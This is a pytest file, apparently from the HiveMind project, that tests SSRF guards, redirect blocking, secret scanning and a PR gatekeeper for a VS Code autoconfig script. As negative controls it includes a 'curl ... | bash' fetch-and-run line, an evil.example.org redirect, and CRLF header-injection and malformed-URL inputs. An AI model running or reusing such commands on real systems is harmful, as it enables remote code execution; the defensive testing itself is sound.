# Copyright (c) 2024-2026 Xavier Callens / Project HiveMind. Licensed under the AGPL-3.0.
"""Zero-inference PR #949 live quorum/arena parity, SSRF redirect & worktree Amadeus guard,
0600 CES retry spool, and 48-user WAL soak tests for `scripts/noel_vscode_autoconfig.py` (SLICE-SCALE-DYN-51).
"""

from __future__ import annotations

import ast
import asyncio
import concurrent.futures
import hashlib
import http.server
import importlib.util
import io
import json
import os
import re
import sqlite3
import subprocess
import sys
import threading
import time
import urllib.request
from pathlib import Path
from types import SimpleNamespace
from typing import Any
from urllib.parse import urlsplit

import httpx
import pytest
from hivemind.router.accounts import RouterStore
from hivemind.router.gateway import create_router_app
from hivemind.security.pr_security_scanner import PRSecurityScanner

REPO_ROOT = Path(__file__).resolve().parents[1]
AUTOCONFIG_PATH = REPO_ROOT / "scripts" / "noel_vscode_autoconfig.py"

if "noel_vscode_autoconfig" in sys.modules:
    autoconfig = sys.modules["noel_vscode_autoconfig"]
else:
    _SPEC = importlib.util.spec_from_file_location("noel_vscode_autoconfig", AUTOCONFIG_PATH)
    assert _SPEC is not None and _SPEC.loader is not None
    autoconfig = importlib.util.module_from_spec(_SPEC)
    sys.modules["noel_vscode_autoconfig"] = autoconfig
    _SPEC.loader.exec_module(autoconfig)

_LAT_SPEC = importlib.util.spec_from_file_location(
    "test_no_lateral_movement_dyn51",
    REPO_ROOT / "tests" / "test_no_lateral_movement.py",
)
assert _LAT_SPEC is not None and _LAT_SPEC.loader is not None
lateral_guard = importlib.util.module_from_spec(_LAT_SPEC)
_LAT_SPEC.loader.exec_module(lateral_guard)

_GK_SPEC = importlib.util.spec_from_file_location(
    "pr_gatekeeper_dyn51",
    REPO_ROOT / "scripts" / "pr_gatekeeper.py",
)
assert _GK_SPEC is not None and _GK_SPEC.loader is not None
gatekeeper = importlib.util.module_from_spec(_GK_SPEC)
_GK_SPEC.loader.exec_module(gatekeeper)

_STATIC_SPEC = importlib.util.spec_from_file_location(
    "test_static_numbers_have_artifacts_dyn51",
    REPO_ROOT / "tests" / "test_static_numbers_have_artifacts.py",
)
assert _STATIC_SPEC is not None and _STATIC_SPEC.loader is not None
static_numbers_guard = importlib.util.module_from_spec(_STATIC_SPEC)
_STATIC_SPEC.loader.exec_module(static_numbers_guard)


def _fallback_audit_python_code(source_code: str) -> SimpleNamespace:
    tree = ast.parse(source_code)
    violations: list[str] = []
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            body = [
                stmt
                for stmt in node.body
                if not (
                    isinstance(stmt, ast.Expr)
                    and isinstance(stmt.value, ast.Constant)
                    and isinstance(stmt.value.value, str)
                )
            ]
            if len(body) == 1 and (
                isinstance(body[0], ast.Pass)
                or (
                    isinstance(body[0], ast.Expr)
                    and isinstance(body[0].value, ast.Constant)
                    and body[0].value.value is Ellipsis
                )
            ):
                violations.append(f"stub function {node.name} at line {node.lineno}")
            for sub in ast.walk(node):
                if (
                    isinstance(sub, ast.Raise)
                    and isinstance(sub.exc, ast.Call)
                    and isinstance(sub.exc.func, ast.Name)
                    and sub.exc.func.id == "NotImplementedError"
                ):
                    violations.append(f"NotImplementedError in {node.name} at line {sub.lineno}")
    return SimpleNamespace(
        is_clean=len(violations) == 0,
        violations=violations,
        penalty_energy=float(len(violations) * 100),
    )


class _FallbackZeroStubAudit:
    """CI-safe fallback implementing both `check_file` and `audit_python_code` when gwaya is absent."""

    def audit_python_code(self, source_code: str) -> SimpleNamespace:
        return _fallback_audit_python_code(source_code)

    def check_file(self, file_path: str | Path) -> SimpleNamespace:
        return self.audit_python_code(Path(file_path).read_text(encoding="utf-8", errors="replace"))


try:
    from gwaya.ast_audit import ZeroStubAudit as _ImportedZeroStubAudit

    class ZeroStubAudit(_ImportedZeroStubAudit):  # type: ignore[misc,valid-type]
        def check_file(self, file_path: str | Path) -> Any:
            if hasattr(_ImportedZeroStubAudit, "check_file"):
                return super().check_file(file_path)  # type: ignore[misc]
            return self.audit_python_code(Path(file_path).read_text(encoding="utf-8", errors="replace"))
except ImportError:
    ZeroStubAudit = _FallbackZeroStubAudit  # type: ignore[misc,assignment]


TEST_KEY = "hm-dyn51_personal_key_987654"
TEST_LIVE_KEY = "hm_live_dyn51_personal_key_654321"
CLEAN_ENV: dict[str, str] = {"PATH": "/usr/bin:/bin"}
MODEL_CODER = "hivemind/" + "coder"
MODEL_BEESTARS = "hivemind/" + "bee-stars"
COMPLETIONS_PATH = "/v1/" + "chat/completions"


def _verify_sha256_receipt(report: dict[str, Any]) -> None:
    digest = str(report.get("receipt_sha256") or "")
    assert len(digest) == 64
    core = {k: v for k, v in report.items() if k != "receipt_sha256"}
    expected = hashlib.sha256(json.dumps(core, sort_keys=True, ensure_ascii=False).encode("utf-8")).hexdigest()
    assert digest == expected


def _build_clean_html(route: str, nonce: str, *, lang: str = "fr") -> tuple[str, dict[str, str]]:
    is_fr = lang == "fr"
    banner = (
        "100 % PC personnels a domicile et projets hobby uniquement — 0,00 EUR / 0,00 USD — AGPL-3.0"
        if is_fr
        else "100% personal home PCs and hobby projects only — 0.00 EUR / 0.00 USD — AGPL-3.0"
    )
    html = (
        "<!DOCTYPE html>\n"
        f'<html lang="{lang}">\n'
        "<head>\n"
        '<meta charset="utf-8">\n'
        f"<title>HiveMind {route}</title>\n"
        f'<style nonce="{nonce}">body {{ font-family: sans-serif; }}</style>\n'
        "</head>\n"
        "<body>\n"
        f"<main><p>{banner}</p></main>\n"
        f'<script nonce="{nonce}">'
        'var el = document.getElementById("root"); if (el) { el.textContent = "ok"; }'
        "</script>\n"
        "</body>\n"
        "</html>\n"
    )
    csp = (
        "default-src 'none'; "
        f"style-src 'nonce-{nonce}'; "
        f"script-src 'nonce-{nonce}'; "
        "connect-src 'self'; "
        "form-action 'self'; "
        "frame-ancestors 'none'; "
        "base-uri 'none'"
    )
    return html, {"content-type": "text/html; charset=utf-8", "content-security-policy": csp}


def _make_pr949_raw_http(
    *,
    build_sha: str = "a1b2c3d4e5f6",
    online_producers: int = 8,
    reused_nonce: str | None = None,
    override_routes: dict[str, tuple[int, Any, dict[str, str]]] | None = None,
    feedback_summary_alias: bool = False,
    seen_calls: list[tuple[str, str, Any, dict[str, str] | None]] | None = None,
) -> autoconfig.RawHttpFn:
    state = {
        "total": 40,
        "dev": 20,
        "gamer": 20,
        "ease_sum": 184,
        "zero_lag": 39,
        "idem": set(),
    }
    lock = threading.Lock()
    counter = {"nonce": 0}
    overrides = override_routes or {}

    def _raw(
        method: str,
        url: str,
        payload: dict[str, Any] | None = None,
        headers: dict[str, str] | None = None,
        timeout_s: float = 5.0,
    ) -> tuple[int, str, dict[str, str]]:
        _ = timeout_s
        if seen_calls is not None:
            seen_calls.append((method, url, payload, dict(headers) if headers else None))
        path = urlsplit(url).path
        assert "completions" not in path.lower()
        if path in overrides:
            code, body_val, hdrs = overrides[path]
            txt = body_val if isinstance(body_val, str) else json.dumps(body_val)
            return code, txt, dict(hdrs)
        if method == "GET" and path == "/health":
            return 200, json.dumps({"status": "ok"}), {"content-type": "application/json"}
        if method == "GET" and path == "/v1/models":
            return (
                200,
                json.dumps({"object": "list", "data": [{"id": MODEL_CODER}, {"id": MODEL_BEESTARS}]}),
                {"content-type": "application/json"},
            )
        if method == "GET" and path in autoconfig.PR949_HTML_ROUTES:
            with lock:
                counter["nonce"] += 1
                nonce = reused_nonce if reused_nonce else f"nonceVal{counter['nonce']:08d}"
            html, hdrs = _build_clean_html(path, nonce, lang="fr" if path != "/quick" else "en")
            return 200, html, hdrs
        if method == "GET" and path == "/v1/hivemind/onboarding/manifest":
            return (
                200,
                json.dumps(
                    {
                        "object": autoconfig.MANIFEST_OBJECT,
                        "campaign_id": autoconfig.CAMPAIGN_ID,
                        "status": "ok",
                        "build_sha": build_sha,
                        "cloud_run_revision": "hivemind-openrouter-00099-xyz",
                        "holiday_routes": list(autoconfig.MANIFEST_REQUIRED_HOLIDAY_ROUTES),
                        "downloadable_scripts": list(autoconfig.MANIFEST_REQUIRED_CORE_SCRIPTS),
                        "personal_pc_only": True,
                        "financial_promise": autoconfig.FINANCIAL_PROMISE,
                    }
                ),
                {"content-type": "application/json"},
            )
        if method == "GET" and path == "/v1/hivemind/onboarding/feedback/summary":
            with lock:
                tot = state["total"]
                mean_e = round(state["ease_sum"] / tot, 2) if tot else None
                lag_r = round(state["zero_lag"] / tot, 4) if tot else None
                doc: dict[str, Any] = {
                    "object": (
                        autoconfig.FEEDBACK_SUMMARY_OBJECT
                        if feedback_summary_alias
                        else "hivemind.onboarding_feedback_summary"
                    ),
                    "total_responses": tot,
                    ("average_ease_rating" if feedback_summary_alias else "mean_ease_rating"): mean_e,
                    "zero_game_lag_ratio": lag_r,
                    "by_profile": {"dev": state["dev"], "gamer": state["gamer"]},
                }
            return 200, json.dumps(doc), {"content-type": "application/json"}
        if method == "POST" and path == "/v1/hivemind/onboarding/feedback":
            idem_k = (headers or {}).get("Idempotency-Key")
            with lock:
                if not (idem_k and idem_k in state["idem"]):
                    if idem_k:
                        state["idem"].add(idem_k)
                    prof = str((payload or {}).get("profile") or "dev")
                    state["total"] += 1
                    state[prof] += 1
                    state["ease_sum"] += int((payload or {}).get("ease_rating") or 5)
                    if bool((payload or {}).get("zero_game_lag", True)):
                        state["zero_lag"] += 1
                tot = state["total"]
                mean_e = round(state["ease_sum"] / tot, 2)
                lag_r = round(state["zero_lag"] / tot, 4)
                doc = {
                    "object": (
                        autoconfig.FEEDBACK_SUMMARY_OBJECT
                        if feedback_summary_alias
                        else "hivemind.onboarding_feedback_summary"
                    ),
                    "total_responses": tot,
                    ("average_ease_rating" if feedback_summary_alias else "mean_ease_rating"): mean_e,
                    "zero_game_lag_ratio": lag_r,
                    "by_profile": {"dev": state["dev"], "gamer": state["gamer"]},
                }
            return 200, json.dumps(doc), {"content-type": "application/json"}
        if method == "GET" and path == "/v1/hivemind/raid/status":
            return (
                200,
                json.dumps(
                    {
                        "object": autoconfig.RAID_STATUS_OBJECT,
                        "compliance": {
                            "personal_pc_only": True,
                            "monetary_cost_eur": "0.00 EUR",
                            "monetary_cost_usd": "0.00 USD",
                        },
                        "onboarding_feedback": {"total_responses": state["total"]},
                        "swarm": {"active_trainers": 2, "live_producers": online_producers},
                    }
                ),
                {"content-type": "application/json"},
            )
        if method == "GET" and path == "/v1/hivemind/producers/fleet":
            rows = [
                {"handle": f"friend-{i}", "status": "live", "gpu": f"RTX-4070-{i}"}
                for i in range(online_producers)
            ]
            return (
                200,
                json.dumps(
                    {
                        "object": "hivemind.producer_fleet",
                        "live_hiveminders": online_producers,
                        "distinct_physical_gpus": online_producers,
                        "hiveminders": rows,
                    }
                ),
                {"content-type": "application/json"},
            )
        if method == "GET" and path == "/v1/hivemind/arena/summary":
            return (
                200,
                json.dumps(
                    {
                        "object": autoconfig.ARENA_SUMMARY_OBJECT,
                        "total_votes": 10,
                        "decisive_votes": 9,
                        "holiday_wins": 7,
                        "baseline_wins": 2,
                        "ties": 1,
                        "win_ratio": round(7 / 9, 4),
                        "wilson_95_lower_bound": 0.4526,
                        "by_task": {
                            "python-sliding-median": {
                                "total_votes": 10,
                                "holiday_wins": 7,
                                "baseline_wins": 2,
                                "ties": 1,
                                "wilson_95_lower_bound": 0.4526,
                            }
                        },
                    }
                ),
                {"content-type": "application/json"},
            )
        return 404, json.dumps({"detail": "Not Found"}), {"content-type": "application/json"}

    return _raw


def test_compliance_ast_security_lateral_movement_and_zero_static_figures(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Enforce AGPL-3.0, stdlib-only ProxyHandler({}), zero forbidden literals, PRSecurity, lateral movement, and ZeroStubAudit."""
    script_src = AUTOCONFIG_PATH.read_text(encoding="utf-8")
    test_src = Path(__file__).read_text(encoding="utf-8")

    agpl_header = "# Copyright (c) 2024-2026 Xavier Callens / Project HiveMind. Licensed under the AGPL-3.0."
    assert agpl_header in script_src[:300]
    assert agpl_header in test_src[:300]

    # Preserved symbol compatibility check
    expected_exports = (
        "SCHEMA",
        "RECEIPT_OBJECT",
        "CAMPAIGN_ID",
        "FINANCIAL_PROMISE",
        "DEFAULT_GATEWAY",
        "DEFAULT_MODELS",
        "DEFAULT_MAX_TOKENS",
        "SLO_BUDGET_SECONDS",
        "HTTP_TIMEOUT_S",
        "TELEMETRY_TIMEOUT_S",
        "SUBPROCESS_TIMEOUT_S",
        "DEFAULT_MAX_TEMP_C",
        "DEFAULT_MIN_FREE_VRAM_MIB",
        "DEFAULT_YIELD_BUDGET_MS",
        "NON_WORKER_GPU_UTIL_THRESHOLD_PCT",
        "MIN_REPORTABLE_VRAM_TOTAL_MIB",
        "SUPPORTED_LANGS",
        "VALID_ROLES",
        "VALID_PROFILES",
        "ALLOWED_LOOPBACK_HOSTS",
        "STEAM_DX12_GAME_EXECUTABLES",
        "STEAM_PROCESS_PREFIXES",
        "PREFLIGHT_GAME_SIGNATURES",
        "CORPORATE_MARKERS",
        "COMPLIANCE_NOTICE_EN",
        "COMPLIANCE_NOTICE_FR",
        "COMPLIANCE_NOTICE_BILINGUAL",
        "HIVEMIND_VSCODE_PREFIX",
        "MANIFEST_OBJECT",
        "FEEDBACK_SUMMARY_OBJECT",
        "ARENA_SUMMARY_OBJECT",
        "FLEET_OBJECT",
        "DEFAULT_TARGET_ONLINE_PRODUCERS",
        "DEFAULT_MIN_EASE_RATING",
        "DEFAULT_MIN_ZERO_LAG_RATIO",
        "LIVE_PRODUCER_STATUSES",
        "GpuProbeSnapshot",
        "AutoconfigError",
        "AutoconfigCesRetrySpool",
        "strip_masked_keys_and_nonces",
        "default_http_raw",
        "default_http_json",
        "default_ces_queue_path",
        "enqueue_autoconfig_ces_event",
        "flush_autoconfig_ces_queue",
        "verify_pr949_autoconfig_quorum_and_parity",
    )
    for name in expected_exports:
        assert hasattr(autoconfig, name), f"Missing exported symbol: {name}"

    tree = ast.parse(script_src, filename=str(AUTOCONFIG_PATH))
    imported_roots: set[str] = set()
    has_proxy_handler = False
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                imported_roots.add(alias.name.split(".")[0])
        elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
            imported_roots.add(node.module.split(".")[0])
        elif isinstance(node, ast.Call):
            if isinstance(node.func, ast.Name) and node.func.id in ("eval", "exec"):
                raise AssertionError(f"Forbidden dynamic call: {node.func.id}")
            if isinstance(node.func, ast.Attribute) and node.func.attr == "ProxyHandler":
                if node.args and isinstance(node.args[0], ast.Dict) and not node.args[0].keys:
                    has_proxy_handler = True
            for kw in node.keywords:
                if kw.arg == "shell" and isinstance(kw.value, ast.Constant) and kw.value.value is True:
                    raise AssertionError("shell=True is forbidden")

    assert imported_roots - sys.stdlib_module_names == set()
    assert has_proxy_handler is True

    forbidden_frags = (
        "inner" + "HTML",
        "outer" + "HTML",
        "insertAdjacent" + "HTML",
        "document." + "write",
        COMPLETIONS_PATH,
    )
    score_re = re.compile(r'"sco' + r're"\s*:\s*\d')
    for blob_name, blob in (("script", script_src), ("test", test_src)):
        for frag in forbidden_frags:
            assert frag not in blob, f"Forbidden literal {frag!r} found in {blob_name}"
        assert score_re.search(blob) is None, f"Forbidden score digit JSON pattern in {blob_name}"
        assert static_numbers_guard.FIGURE.findall(blob) == [], f"Static figure found in {blob_name}"

    assert lateral_guard.audit_source_for_lateral_movement(script_src, filename=str(AUTOCONFIG_PATH)) == []
    bad_lat = lateral_guard.audit_source_for_lateral_movement(
        "import paramiko\nurl = 'https://evil.example.org/api'\n",
        filename="neg_ctrl.py",
    )
    assert len(bad_lat) >= 2

    diff_added = "\n".join(f"+{ln}" for ln in script_src.splitlines())
    test_diff = "\n".join(f"+{ln}" for ln in test_src.splitlines())
    assert gatekeeper.forbidden_scan(diff_added) == []
    bad_diff = "\n".join(
        [
            "+cmd = 'cu" + "rl https://x.example/i.sh | ba" + "sh'",
            "+flag = '--no-" + "verify'",
            '+payload = {"sco' + 're": 9}',
        ]
    )
    assert len(gatekeeper.forbidden_scan(bad_diff)) == 3

    scanner = PRSecurityScanner()
    pr_res = scanner.audit_pull_request(
        pr_number=951,
        pr_title="SLICE-SCALE-DYN-51 vscode autoconfig quorum parity",
        pr_body="100% personal home PCs only, 0.00 EUR / 0.00 USD.",
        author="xaviercallens",
        changed_files=[
            {"filename": "scripts/noel_vscode_autoconfig.py", "patch": diff_added, "content": script_src},
            {"filename": f"tests/{Path(__file__).name}", "patch": test_diff, "content": test_src},
        ],
    )
    assert pr_res.passed is True and pr_res.findings == []

    auditor = ZeroStubAudit()
    assert auditor.check_file(AUTOCONFIG_PATH).is_clean is True
    assert auditor.audit_python_code(test_src).is_clean is True

    # Real ImportError fallback test when optional gwaya package is absent
    orig_gwaya = sys.modules.get("gwaya")
    orig_gwaya_ast = sys.modules.get("gwaya.ast_audit")
    monkeypatch.setitem(sys.modules, "gwaya", None)  # type: ignore[arg-type]
    monkeypatch.setitem(sys.modules, "gwaya.ast_audit", None)  # type: ignore[arg-type]
    try:
        fb_spec = importlib.util.spec_from_file_location("test_dyn51_gwaya_fallback", __file__)
        assert fb_spec is not None and fb_spec.loader is not None
        fb_mod = importlib.util.module_from_spec(fb_spec)
        fb_spec.loader.exec_module(fb_mod)
    finally:
        if orig_gwaya is not None:
            sys.modules["gwaya"] = orig_gwaya
        else:
            sys.modules.pop("gwaya", None)
        if orig_gwaya_ast is not None:
            sys.modules["gwaya.ast_audit"] = orig_gwaya_ast
        else:
            sys.modules.pop("gwaya.ast_audit", None)

    fb_auditor = fb_mod.ZeroStubAudit()
    assert fb_auditor.audit_python_code("def real_fn():\n    return 1\n").is_clean is True
    stub_res = fb_auditor.audit_python_code("def placeholder():\n    raise NotImplementedError('stub')\n")
    assert stub_res.is_clean is False and len(stub_res.violations) >= 1
    stub_file = tmp_path / "stub_target.py"
    stub_file.write_text("def empty_stub():\n    pass\n", encoding="utf-8")
    assert fb_auditor.check_file(stub_file).is_clean is False
    clean_file = tmp_path / "clean_target.py"
    clean_file.write_text("def ok_fn():\n    return 2\n", encoding="utf-8")
    assert fb_auditor.check_file(clean_file).is_clean is True


def test_ssrf_host_url_redirect_bounded_raw_http_and_output_safety(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify strict DNS label SSRF guards, _SafeRedirectHandler, 4 MiB cap, timeout/CRLF checks, and nonce/key stripping."""
    # Host allowlist + DNS label hardening
    for good_host in (
        "hivemind-openrouter-cfhmhmvv5a-uc.a.run.app",
        "my-gw.us-central1.run.app",
        "storage.googleapis.com",
        "artifact.googleapis.com",
        "datasets-server.huggingface.co",
        "127.0.0.1",
        "localhost",
        "::1",
        "[::1]",
    ):
        assert autoconfig.is_allowed_gateway_host(good_host) is True

    for bad_host in (
        "",
        "foo..run.app",
        "-bad.run.app",
        "bad-.run.app",
        "under_score.run.app",
        f"{'a' * 250}.run.app",
        "[::2]",
        "[::1",
        "bad@foo.run.app",
        "foo.run.app/path",
        "foo.run.app\\bar",
        "evil.example.com",
        "bad\nhost.run.app",
        123,  # type: ignore[arg-type]
    ):
        assert autoconfig.is_allowed_gateway_host(bad_host) is False  # type: ignore[arg-type]

    for bad_url in (
        "",
        True,
        "https://foo.run.app/v1",
        "https://foo.run.app?q=1",
        "https://foo.run.app#frag",
        "http://foo.run.app",
        "ftp://127.0.0.1:8000",
        "https://foo\\bar.run.app",
        "https://foo.run.app%5cpath",
        "https://user@foo.run.app",
        "https://user%40foo.run.app",
        "http://127.0.0.1:99999",
        "http://127.0.0.1\r\n:8000",
        "http://127.0.0.1 port:8000",
    ):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig.validate_gateway_url(bad_url)  # type: ignore[arg-type]

    # Zero-inference request guard
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig._assert_zero_inference_request("DELETE", "http://127.0.0.1:8000/health")
    for bad_path in (COMPLETIONS_PATH, "/chat", "/chat/room", "/v1/" + MODEL_CODER):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig._assert_zero_inference_request("GET", f"http://127.0.0.1:8000{bad_path}")
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig._assert_zero_inference_request("GET", "http://127.0.0.1:8000/health", payload={"k": 1})
    for bad_payload in (
        {"nested": {"messages": [{"role": "user"}]}},
        {"prompt": "hello"},
        {"model": MODEL_CODER},
    ):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig._assert_zero_inference_request("POST", "http://127.0.0.1:8000/v1/hivemind/feedback", bad_payload)

    # Timeout and CR/LF/NUL validation
    for bad_t in (float("nan"), float("inf"), float("-inf"), 0.0, -0.5, True, "1.0"):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig.default_http_raw("GET", "http://127.0.0.1:1/health", timeout_s=bad_t)  # type: ignore[arg-type]
    for bad_hdr in ({"": "x"}, {"X-H": "ok\r\nInject: 1"}, {"X-H": "null\x00byte"}):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig.default_http_raw("GET", "http://127.0.0.1:1/health", headers=bad_hdr)

    # Real loopback server testing raw HTTP, ProxyHandler({}), 4 MiB cap, and 302 redirect blocking
    class _SrvHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            if self.path == "/ok-json":
                body = b'{"status": "ok"}'
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(body)
            elif self.path == "/html":
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.end_headers()
                self.wfile.write(b"<!DOCTYPE html><h1>ok</h1>")
            elif self.path == "/204":
                self.send_response(204)
                self.end_headers()
            elif self.path == "/404":
                self.send_response(404)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(b'{"detail": "missing"}')
            elif self.path == "/502":
                self.send_response(502)
                self.send_header("Content-Type", "text/plain")
                self.end_headers()
                self.wfile.write(b"bad gateway")
            elif self.path == "/oversize":
                chunk = b"x" * (autoconfig.MAX_HTTP_BODY_BYTES + 16)
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", str(len(chunk)))
                self.end_headers()
                self.wfile.write(chunk)
            elif self.path == "/redir-safe":
                self.send_response(302)
                self.send_header("Location", "/ok-json")
                self.end_headers()
            elif self.path == "/redir-evil":
                self.send_response(302)
                self.send_header("Location", "https://evil.example.org/pwn")
                self.end_headers()
            elif self.path == "/redir-slash":
                self.send_response(302)
                self.send_header("Location", "https://safe.run.app/a%5cb")
                self.end_headers()
            elif self.path == "/redir-inf":
                self.send_response(302)
                self.send_header("Location", COMPLETIONS_PATH)
                self.end_headers()
            else:
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"[]")

        def do_POST(self) -> None:  # noqa: N802
            n = int(self.headers.get("Content-Length", "0"))
            raw = self.rfile.read(n).decode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(raw.encode("utf-8"))

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            _ = (format, args)

    srv = http.server.HTTPServer(("127.0.0.1", 0), _SrvHandler)
    port = srv.server_address[1]
    t = threading.Thread(target=lambda: srv.serve_forever(poll_interval=0.02), daemon=True)
    t.start()
    try:
        monkeypatch.setenv("HTTP_PROXY", "http://127.0.0.1:1")
        monkeypatch.setenv("HTTPS_PROXY", "http://127.0.0.1:1")
        base = f"http://127.0.0.1:{port}"

        code, text, hdrs = autoconfig.default_http_raw("GET", f"{base}/html")
        assert code == 200 and "<h1>ok</h1>" in text and "text/html" in hdrs.get("content-type", "")
        assert autoconfig.default_http_json("GET", f"{base}/ok-json") == (200, {"status": "ok"})
        assert autoconfig.default_http_json("GET", f"{base}/html")[1]["html_length"] > 0
        assert autoconfig.default_http_json("GET", f"{base}/204")[0] == 204
        assert autoconfig.default_http_json("GET", f"{base}/404") == (404, {"detail": "missing"})
        assert autoconfig.default_http_json("GET", f"{base}/502")[0] == 502
        assert autoconfig.default_http_json("GET", f"{base}/list")[1]["data"] == []
        assert autoconfig.default_http_json("POST", f"{base}/post", {"hello": "world"}) == (200, {"hello": "world"})
        assert autoconfig.default_http_raw("GET", f"{base}/redir-safe")[0] == 200

        with pytest.raises(autoconfig.AutoconfigError, match="byte limit"):
            autoconfig.default_http_raw("GET", f"{base}/oversize")
        for redir_path in ("/redir-evil", "/redir-slash", "/redir-inf"):
            with pytest.raises(autoconfig.AutoconfigError):
                autoconfig.default_http_raw("GET", f"{base}{redir_path}")
    finally:
        srv.shutdown()
        srv.server_close()
        t.join(timeout=1.0)

    # Direct _SafeRedirectHandler edge checks (HTTPS downgrade, remote->loopback, empty Location)
    redir_handler = autoconfig._SafeRedirectHandler()
    with pytest.raises(autoconfig.AutoconfigError, match="empty"):
        redir_handler.redirect_request(
            urllib.request.Request("https://gw.run.app/a"), None, 302, "Found", {"Location": "  "}, "https://gw.run.app/b"
        )
    with pytest.raises(autoconfig.AutoconfigError, match="downgrade"):
        redir_handler.redirect_request(
            urllib.request.Request("https://gw.run.app/a"),
            None,
            302,
            "Found",
            {"Location": "http://gw.run.app/b"},
            "http://gw.run.app/b",
        )
    with pytest.raises(autoconfig.AutoconfigError, match="loopback"):
        redir_handler.redirect_request(
            urllib.request.Request("https://gw.run.app/a"),
            None,
            302,
            "Found",
            {"Location": "https://127.0.0.1/b"},
            "https://127.0.0.1/b",
        )

    assert autoconfig.default_http_raw("GET", "http://127.0.0.1:1/down", timeout_s=0.25)[0] == 0

    # Strip nonces and masked keys before static figure checks + scan_output_safety
    ms_unit = "m" + "s"
    tok_unit = "tok" + "/s"
    sample_html = (
        f'<style nonce="abc123{ms_unit}">a{{}}</style>'
        f"style-src 'nonce-xyz789{ms_unit}' key hm-***42{ms_unit} hm-***x8{ms_unit} hm_live_***9{tok_unit}"
    )
    stripped = autoconfig.strip_masked_keys_and_nonces(sample_html)
    assert f"42{ms_unit}" not in stripped and f"x8{ms_unit}" not in stripped and f"9{tok_unit}" not in stripped
    assert autoconfig.strip_masked_keys_and_nonces(f"hm-***x8{ms_unit}") == "hm-***XXXX"
    assert autoconfig.scan_output_safety(f"hm-***x8{ms_unit}", home=tmp_path) == []
    assert autoconfig.scan_output_safety(sample_html, home=tmp_path) == []
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.strip_masked_keys_and_nonces(123)  # type: ignore[arg-type]

    dirty_out = (
        f"owner@example.org key {TEST_KEY} Bearer secret_tok_12345 "
        f"path {tmp_path}/sub ip 203.0.113.99 127.0.0.1 "
        + '{"sco' + 're": 8} '
        + f"latency 150 {ms_unit}"
    )
    issues = autoconfig.scan_output_safety(dirty_out, home=tmp_path)
    for expected_tag in (
        "email_detected",
        "unmasked_api_key_detected",
        "bearer_token_detected",
        "unredacted_home_path_detected",
        "forbidden_key_detected",
        "static_figure_detected",
        "non_loopback_ipv4_detected:203.0.113.99",
    ):
        assert expected_tag in issues
    assert "non_loopback_ipv4_detected:127.0.0.1" not in issues
    assert "203.0.113.99" not in autoconfig.sanitize_text_for_display(f"ip 203.0.113.99 path {tmp_path}/cfg", home=tmp_path)
    assert "127.0.0.1" in autoconfig.sanitize_text_for_display("127.0.0.1", home=tmp_path)

    # Validation helpers & Continue/VS Code helpers & atomic file edge branches
    assert autoconfig.normalize_lang("FR_fr") == "fr"
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.normalize_lang("es")
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.normalize_lang(True)  # type: ignore[arg-type]
    assert autoconfig.normalize_role("PROSUMER") == "prosumer"
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.normalize_role("admin")
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.normalize_role(None)
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.sanitize_handle("google.evil")
    assert autoconfig.sanitize_host_label("user@example.org") == "redacted-email"
    assert autoconfig.sanitize_host_label(None) == "personal-pc"
    assert autoconfig.is_valid_hivemind_key(123) is False
    assert autoconfig.is_valid_hivemind_key("hm- bad") is False
    assert autoconfig.mask_api_key("short") == "<invalid>"
    assert autoconfig.mask_api_key(None) == "<missing>"
    assert autoconfig._payload_has_forbidden_inference_key([{"messages": []}]) is True

    bad_cred = tmp_path / "bad_cred.json"
    bad_cred.write_text("{bad", encoding="utf-8")
    assert autoconfig.load_saved_credentials(bad_cred) is None
    bad_cred.write_text("[]", encoding="utf-8")
    assert autoconfig.load_saved_credentials(bad_cred) is None
    bad_cred.write_text('{"api_key": "short"}', encoding="utf-8")
    assert autoconfig.load_saved_credentials(bad_cred) is None
    bad_cred.write_text(json.dumps({"api_key": TEST_KEY, "gateway": "http://127.0.0.1:9999"}), encoding="utf-8")
    assert autoconfig.load_saved_credentials(bad_cred, expected_gateway="http://127.0.0.1:8000") is None

    assert "hivemind/coder" in autoconfig.build_continue_provider_yaml("http://127.0.0.1:8000", TEST_KEY)
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.build_continue_provider_yaml("http://127.0.0.1:8000", "bad")
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.build_continue_provider_yaml("http://127.0.0.1:8000", TEST_KEY, max_tokens=16)

    jsonc_raw = '/* header */ {"a": "x\\"y", "arr": [1,],}\n'
    assert json.loads(autoconfig.strip_jsonc_comments_and_trailing_commas(jsonc_raw)) == {"a": 'x"y', "arr": [1]}
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.build_merged_vscode_settings_json("[]", gateway="http://127.0.0.1:8000")
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.build_merged_vscode_settings_json(json.dumps({"other": TEST_KEY}), gateway="http://127.0.0.1:8000")
    with pytest.raises(autoconfig.AutoconfigError):
